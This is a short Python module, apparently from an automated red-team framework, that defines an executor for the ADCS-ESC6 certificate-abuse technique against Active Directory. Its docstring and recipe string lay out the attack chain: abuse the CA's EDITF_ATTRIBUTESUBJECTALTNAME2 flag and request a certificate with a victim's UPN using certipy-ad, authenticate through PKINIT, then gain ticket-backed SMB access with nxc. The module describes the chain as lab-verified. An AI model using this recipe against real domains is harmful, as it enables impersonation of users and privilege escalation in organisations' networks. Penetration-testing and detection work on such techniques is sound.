"""ADCS-ESC6: CA EDITF_ATTRIBUTESUBJECTALTNAME2 permits the requested SAN/UPN.

Use ``req -upn <impersonate>`` on an authentication template that normally
forbids requester-supplied SAN, then auth (PKINIT) and nxc ticket-backed access.
A live lab proof covered the CA flag, request, PKINIT, and ticket-backed access on 2026-11-29.
Issuance without successful use never proves escalation.
Rollback destroys the issued PFX and cache; no CA setting is changed.
"""
from ._adcs_request_common import ADCSRequestExecutor


class ADCSESC6Executor(ADCSRequestExecutor):
    technique = "ADCS-ESC6"
    retention_supported = True
    verified_recipe = True
    template_default = "User"
    template_description = "Authentication template normally forbidding requester-supplied SAN."
    recipe_ref = ("Lab-verified ADCS-ESC6: CA EDITF_ATTRIBUTESUBJECTALTNAME2; "
                  "certipy-ad req -template <User> -upn <victim> -> auth (PKINIT) "
                  "-> nxc smb --use-kcache; verified key-material destruction")
